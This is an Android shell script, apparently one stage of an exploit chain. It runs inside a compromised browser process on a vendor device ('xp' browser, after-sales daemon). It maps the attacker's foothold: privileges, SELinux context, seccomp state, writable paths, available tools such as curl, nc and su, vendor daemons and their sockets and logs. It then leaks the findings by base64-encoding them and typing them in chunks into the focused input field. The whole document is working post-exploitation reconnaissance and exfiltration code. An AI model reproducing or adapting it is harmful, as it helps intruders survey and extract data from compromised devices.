#!/system/bin/sh
# Item 16 iteration 10 read-only no-ADB survey.
# Runs as the focused platform_app sh child of the browser GPU process.

OUT=/sdcard/Download/q8
Q7=/sdcard/Download/q7
T=/system/bin/toybox
INPUT=/system/bin/input
CHUNK=128

cleanup() {
  rm -f /sdcard/Download/.xp8w.$$ /sdcard/.xp8w.$$ 2>/dev/null
  rm -f /data/data/com.xp.xpbrowser/.xp8w.$$ 2>/dev/null
  rm -f /data/local/tmp/.xp8w.$$ 2>/dev/null
}
trap cleanup 0 1 2 15

one() {
  "$T" tr '\r\n' ';' 2>/dev/null
}

path_test() {
  p=$1
  w=write_denied
  f="$p/.xp8w.$$"
  if ( : > "$f" ) 2>/dev/null; then
    w=write_ok
    rm -f "$f" 2>/dev/null
  fi
  r=read_denied
  if ( "$T" ls -A "$p" >/dev/null ) 2>/dev/null; then
    r=read_ok
  fi
  s=search_denied
  [ -x "$p" ] && s=search_ok
  printf '%s|%s|%s' "$w" "$r" "$s"
}

file_access() {
  p=$1
  if o=$("$T" ls -ld "$p" 2>&1); then
    d=file
    [ -d "$p" ] && d=dir
    r=read_denied
    [ -r "$p" ] && r=read_ok
    x=exec_no
    [ -x "$p" ] && x=exec_yes
    printf 'visible|%s|%s|%s' "$d" "$r" "$x"
  else
    printf 'unseen|%s' "$(printf '%s\n' "$o" | "$T" head -1 | "$T" cut -c1-100 | one)"
  fi
}

proc_state() {
  n=$1
  l=$("$T" ps -A -o PID,USER,NAME 2>/dev/null | "$T" grep " $n\$" | "$T" head -1)
  if [ -z "$l" ]; then
    printf 'not_visible'
    return
  fi
  set -- $l
  pid=$1
  usr=$2
  u=$("$T" grep '^Uid:' "/proc/$pid/status" 2>/dev/null | one)
  sc=$("$T" grep '^Seccomp:' "/proc/$pid/status" 2>/dev/null | one)
  c=$(cat "/proc/$pid/attr/current" 2>/dev/null | one)
  printf 'pid=%s|user=%s|%s|%s|%s' "$pid" "$usr" "${u:-uid=denied}" "${sc:-seccomp=denied}" "${c:-ctx=denied}"
}

id_line=$(id 2>&1 | one)
uid_num=$(id -u 2>/dev/null | "$T" tr -d '\r\n ')
ctx_line=$(cat /proc/$$/attr/current 2>&1 | one)
self_ctx=$(cat /proc/self/attr/current 2>&1 | one)
status_line=$("$T" grep -E '^(Name|Pid|PPid|Uid|Gid|Groups|Cap|Seccomp|NoNewPrivs):' /proc/$$/status 2>/dev/null | one)
seccomp=$("$T" grep '^Seccomp:' /proc/$$/status 2>/dev/null | "$T" sed 's/^Seccomp:[[:space:]]*//' | "$T" tr -d '\r\n ')
enforce=$(getenforce 2>&1 | one)

q7_exists=0
q7_size=-
q7_line=-
if [ -e "$Q7" ]; then
  q7_exists=1
  q7_size=$("$T" wc -c < "$Q7" 2>/dev/null | "$T" tr -d '\r\n ')
  q7_line=$("$T" head -1 "$Q7" 2>/dev/null | one)
fi

download_status=$(path_test /sdcard/Download)
sdcard_status=$(path_test /sdcard)
app_status=$(path_test /data/data/com.xp.xpbrowser)
tmp_status=$(path_test /data/local/tmp)

download_names=$("$T" ls -A /sdcard/Download 2>/dev/null | "$T" head -20 | "$T" tr '\r\n' ',')
tmp_names=$("$T" ls -A /data/local/tmp 2>/dev/null | "$T" head -20 | "$T" tr '\r\n' ',')

tool_list=
for p in /system/bin/curl /system/bin/nc /system/bin/toybox /system/bin/am /system/bin/input /system/bin/sh /system/bin/app_process /system/bin/pm /system/bin/cmd /system/bin/getprop /system/bin/getenforce /system/bin/su /system/bin/busybox; do
  if [ -e "$p" ]; then
    x=0
    [ -x "$p" ] && x=1
    tool_list="$tool_list${p##*/}:1/$x,"
  else
    tool_list="$tool_list${p##*/}:0/0,"
  fi
done

toybox_count=$("$T" 2>/dev/null | "$T" wc -w | "$T" tr -d '\r\n ')
curl_out=$(/system/bin/curl --version 2>&1)
curl_rc=$?
curl_line=$(printf '%s\n' "$curl_out" | "$T" head -1 | one)
am_out=$(/system/bin/am get-current-user 2>&1)
am_rc=$?
am_line=$(printf '%s\n' "$am_out" | one)

prop_list=
for spec in type:ro.build.type release:ro.build.version.release sdk:ro.build.version.sdk device:ro.product.device abi:ro.product.cpu.abi debug:ro.debuggable secure:ro.secure; do
  k=${spec%%:*}
  prop=${spec#*:}
  v=$(getprop "$prop" 2>/dev/null | one)
  prop_list="$prop_list$k=$v,"
done

xs_proc=$(proc_state xpaftersalesd)
nm_proc=$(proc_state netmonitor)
ps_count=$("$T" ps -A 2>/dev/null | "$T" wc -l | "$T" tr -d '\r\n ')
xs_file=$(file_access /system/bin/xpaftersalesd)
nm_file=$(file_access /system/bin/netmonitor)
xs_sock=$(file_access /dev/socket/xpaftersalesd)
xs_sockw=$(file_access /dev/socket/xpaftersalesdw)
loga_file=$(file_access /data/Log/aftersales)
cache_file=$(file_access /cache/aftersales)
feature=-
for f in /system/etc/xpfeature/*/system.json; do
  [ -r "$f" ] || continue
  v=$("$T" tr '{}' '\n\n' < "$f" 2>/dev/null | "$T" grep 'config_xp_netmonitor_enable' | "$T" head -1 | "$T" cut -c1-200 | one)
  if [ -n "$v" ]; then
    feature=$v
    break
  fi
done

q8_body=$(
{
  printf 'XP8_START=1\n'
  printf 'XP8_TIME=%s\n' "$(date 2>&1 | one)"
  printf 'XP8_ID=%s\n' "$id_line"
  printf 'XP8_CTX=%s\n' "$ctx_line"
  printf 'XP8_SELF_CTX=%s\n' "$self_ctx"
  printf 'XP8_ENFORCE=%s\n' "$enforce"
  printf 'XP8_STATUS=%s\n' "$status_line"
  printf 'XP8_Q7=%s|%s|%s\n' "$q7_exists" "$q7_size" "$q7_line"
  printf 'XP8_PATH|/sdcard/Download|%s\n' "$download_status"
  printf 'XP8_PATH|/sdcard|%s\n' "$sdcard_status"
  printf 'XP8_PATH|/data/data/com.xp.xpbrowser|%s\n' "$app_status"
  printf 'XP8_PATH|/data/local/tmp|%s\n' "$tmp_status"
  printf 'XP8_LIST|/sdcard/Download|BEGIN\n'
  "$T" ls -la /sdcard/Download 2>&1 | "$T" head -40
  printf 'XP8_LIST|/sdcard/Download|END\n'
  printf 'XP8_LIST|/data/local/tmp|BEGIN\n'
  "$T" ls -la /data/local/tmp 2>&1 | "$T" head -40
  printf 'XP8_LIST|/data/local/tmp|END\n'
  printf 'XP8_TOOLS=%s\n' "$tool_list"
  printf 'XP8_TOYBOX=%s\n' "$toybox_count"
  printf 'XP8_CURL=%s|%s\n' "$curl_rc" "$curl_line"
  printf 'XP8_AM_GETUSER=%s|%s\n' "$am_rc" "$am_line"
  printf 'XP8_PROPS=%s\n' "$prop_list"
  for prop in ro.build.type ro.build.version.release ro.build.version.sdk ro.product.device ro.product.cpu.abi ro.debuggable ro.secure; do
    printf 'XP8_PROP|%s|%s\n' "$prop" "$(getprop "$prop" 2>/dev/null | one)"
  done
  printf 'XP8_PROC_XS=%s\n' "$xs_proc"
  printf 'XP8_PROC_NM=%s\n' "$nm_proc"
  printf 'XP8_PROC_LIST|BEGIN\n'
  "$T" ps -A -o PID,USER,NAME 2>&1 | "$T" grep -E 'xpaftersalesd|netmonitor'
  printf 'XP8_PROC_LIST|END\n'
  printf 'XP8_FILE|/system/bin/xpaftersalesd|%s\n' "$xs_file"
  printf 'XP8_FILE|/system/bin/netmonitor|%s\n' "$nm_file"
  printf 'XP8_FILE|/dev/socket/xpaftersalesd|%s\n' "$xs_sock"
  printf 'XP8_FILE|/dev/socket/xpaftersalesdw|%s\n' "$xs_sockw"
  printf 'XP8_FILE|/data/Log/aftersales|%s\n' "$loga_file"
  printf 'XP8_FILE|/cache/aftersales|%s\n' "$cache_file"
  printf 'XP8_PS_COUNT|%s\n' "$ps_count"
  printf 'XP8_LIST|/data/Log/aftersales|BEGIN\n'
  "$T" ls -la /data/Log/aftersales 2>&1 | "$T" head -20
  printf 'XP8_LIST|/data/Log/aftersales|END\n'
  printf 'XP8_XPFEATURE=%s\n' "${feature:--}"
  printf 'XP8_DONE=1\n'
} 2>&1
)
q8_ok=0
if printf '%s\n' "$q8_body" > "$OUT" 2>/dev/null; then
  q8_ok=1
fi

echo_body=$(
{
  printf 'XP8_UID=%s\n' "$uid_num"
  printf 'XP8_CTX=%s\n' "$ctx_line"
  printf 'XP8_SELF_CTX=%s\n' "$self_ctx"
  printf 'XP8_SECCOMP=%s\n' "${seccomp:--}"
  printf 'XP8_ENFORCE=%s\n' "$enforce"
  printf 'XP8_Q7=%s|%s|%s\n' "$q7_exists" "$q7_size" "$q7_line"
  printf 'XP8_Q8=%s\n' "$q8_ok"
  printf 'XP8_PATH_DOWNLOAD=%s\n' "$download_status"
  printf 'XP8_PATH_SDCARD=%s\n' "$sdcard_status"
  printf 'XP8_PATH_APP=%s\n' "$app_status"
  printf 'XP8_PATH_TMP=%s\n' "$tmp_status"
  printf 'XP8_LIST_DOWNLOAD=%s\n' "$download_names"
  printf 'XP8_LIST_TMP=%s\n' "$tmp_names"
  printf 'XP8_TOOLS=%s\n' "$tool_list"
  printf 'XP8_TOYBOX=%s\n' "$toybox_count"
  printf 'XP8_CURL=%s|%s\n' "$curl_rc" "$curl_line"
  printf 'XP8_AM_GETUSER=%s|%s\n' "$am_rc" "$am_line"
  printf 'XP8_PROPS=%s\n' "$prop_list"
  printf 'XP8_PROC_XS=%s\n' "$xs_proc"
  printf 'XP8_PROC_NM=%s\n' "$nm_proc"
  printf 'XP8_PS_COUNT=%s\n' "$ps_count"
  printf 'XP8_FILE_XS=%s\n' "$xs_file"
  printf 'XP8_FILE_NM=%s\n' "$nm_file"
  printf 'XP8_FILE_XS_SOCK=%s\n' "$xs_sock"
  printf 'XP8_FILE_XS_SOCKW=%s\n' "$xs_sockw"
  printf 'XP8_FILE_LOGA=%s\n' "$loga_file"
  printf 'XP8_FILE_CACHE=%s\n' "$cache_file"
  printf 'XP8_XPFEATURE=%s\n' "$feature"
  printf 'XP8_ECHO_VERSION=10\n'
  printf 'XP8_ECHO_CHUNK=%s\n' "$CHUNK"
  printf 'XP8_DONE=1\n'
} 2>&1
)

echo_result=fail
echo_chars=0
msg=
if [ -x "$INPUT" ] && [ -n "$echo_body" ]; then
  enc=$(printf '%s' "$echo_body" | "$T" base64 2>/dev/null | "$T" tr -d '\r\n=' | "$T" tr '+/' '-_')
  enc_len=${#enc}
  if [ "$enc_len" -gt 0 ]; then
    msg="X8.$enc_len.$enc.END"
  else
    hex=$(printf '%s' "$echo_body" | "$T" od -An -v -tx1 2>/dev/null | "$T" tr -d ' \r\n')
    hex_len=${#hex}
    if [ "$hex_len" -gt 0 ]; then
      msg="H8.$hex_len.$hex.END"
    fi
  fi
fi
if [ -n "$msg" ]; then
    echo_chars=${#msg}
    pos=1
    echo_result=ok
    while [ "$pos" -le "$echo_chars" ]; do
      end=$((pos + CHUNK - 1))
      chunk=$(printf '%s' "$msg" | "$T" cut -c "$pos-$end")
      "$INPUT" text "$chunk" </dev/null 2>/dev/null || echo_result=fail
      pos=$((end + 1))
      "$T" sleep 0.08 2>/dev/null || true
    done
fi
printf 'XP8_ECHO|input_text|%s|%s\n' "$echo_result" "$echo_chars" >> "$OUT" 2>/dev/null
